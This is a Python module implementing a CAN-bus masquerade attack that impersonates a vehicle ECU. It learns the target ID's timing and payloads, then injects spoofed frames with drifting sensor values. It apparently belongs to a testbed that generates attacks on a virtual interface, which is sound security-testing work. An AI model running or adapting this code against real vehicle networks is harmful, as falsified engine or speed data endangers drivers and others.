"""Masquerade Attack - Impersonate a legitimate ECU."""
import time
import logging
from typing import List, Optional
from .base_attack import BaseAttack, AttackResult

logger = logging.getLogger(__name__)


class MasqueradeAttack(BaseAttack):
    """Most sophisticated attack: impersonate a legitimate ECU.

    Two-phase attack:
    1. Learn phase: Observe target ID's timing and payload pattern
    2. Attack phase: Send frames with correct ID and drifting payload

    The payload gradually changes to manipulate sensor values.
    On real hardware, attacker would also suppress the real ECU.
    """

    def __init__(self, interface: str = "vcan0",
                 target_id: int = 0x43,    # EngineRPMOrSpeed
                 learn_duration_s: float = 3.0,
                 drift_rate: float = 0.02):  # 2% payload change/sec
        """Initialize masquerade attack.

        Args:
            interface: CAN interface name
            target_id: CAN ID to impersonate (default: 0x43 EngineRPM)
            learn_duration_s: Duration of learning phase
            drift_rate: Rate of payload drift per second (0.02 = 2%)
        """
        super().__init__(interface)
        self.target_id = target_id
        self.learn_duration_s = learn_duration_s
        self.drift_rate = drift_rate
        self.learned_interval: Optional[float] = None
        self.learned_payloads: List[bytes] = []

    def learn_pattern(self) -> int:
        """Phase 1: Passively learn target ID's behavior.

        Returns:
            Number of messages observed
        """
        timestamps = []
        end_time = time.time() + self.learn_duration_s
        logger.info(f"Learning pattern for ID 0x{self.target_id:03X} "
                   f"for {self.learn_duration_s}s...")

        while time.time() < end_time:
            msg = self._recv(timeout=0.1)
            if msg and msg.arbitration_id == self.target_id:
                timestamps.append(time.time())
                self.learned_payloads.append(bytes(msg.data))

        if len(timestamps) >= 2:
            intervals = [timestamps[i+1] - timestamps[i]
                        for i in range(len(timestamps)-1)]
            self.learned_interval = sum(intervals) / len(intervals)
            logger.info(f"Learned: interval={self.learned_interval*1000:.1f}ms, "
                       f"{len(self.learned_payloads)} payloads")
        else:
            logger.warning("Not enough messages to learn interval")

        return len(self.learned_payloads)

    def _drift_payload(self, original: bytes, elapsed_s: float) -> bytes:
        """Gradually modify payload to simulate malicious drift.

        Args:
            original: Original payload bytes
            elapsed_s: Seconds since attack start

        Returns:
            Modified payload with drifted values
        """
        result = bytearray(original)
        # Calculate drift amount based on time elapsed
        drift_amount = int(elapsed_s * self.drift_rate * 255)

        # Drift bytes 2-3 (typical signal location for sensor values)
        for i in [2, 3]:
            if i < len(result):
                # Clamp to valid byte range
                new_val = min(255, result[i] + drift_amount)
                result[i] = new_val

        return bytes(result)

    def execute(self, duration_s: float = 5.0) -> AttackResult:
        """Execute masquerade attack for specified duration.

        Args:
            duration_s: Attack duration in seconds

        Returns:
            AttackResult with attack statistics
        """
        # Auto-learn if no patterns stored
        if not self.learned_payloads:
            learned = self.learn_pattern()
            if learned == 0:
                # Use default pattern if learning failed
                logger.warning("Learning failed, using default pattern")
                self.learned_payloads = [b'\x00' * 8]

        # Use learned or default interval
        interval = self.learned_interval or 0.01  # Default 100Hz
        base_payload = self.learned_payloads[-1] if self.learned_payloads else b'\x00' * 8

        count = 0
        start = time.time()
        end_time = start + duration_s
        next_send = time.perf_counter()

        logger.info(f"Masquerading ID 0x{self.target_id:03X} "
                   f"with {self.drift_rate*100}% drift/sec...")

        while time.time() < end_time:
            elapsed = time.time() - start
            payload = self._drift_payload(base_payload, elapsed)

            if self._send(self.target_id, payload):
                count += 1

            next_send += interval
            sleep_time = next_send - time.perf_counter()
            if sleep_time > 0:
                time.sleep(sleep_time)

        # Calculate actual drift achieved
        final_drift = duration_s * self.drift_rate * 100

        return AttackResult(
            attack_type="masquerade",
            start_time=start,
            end_time=time.time(),
            frames_injected=count,
            injected_ids=[self.target_id],
            description=f"Masquerade of ID 0x{self.target_id:03X} "
                       f"with {self.drift_rate*100}% drift/sec, "
                       f"{count} spoofed frames, "
                       f"total drift ~{final_drift:.0f}%"
        )
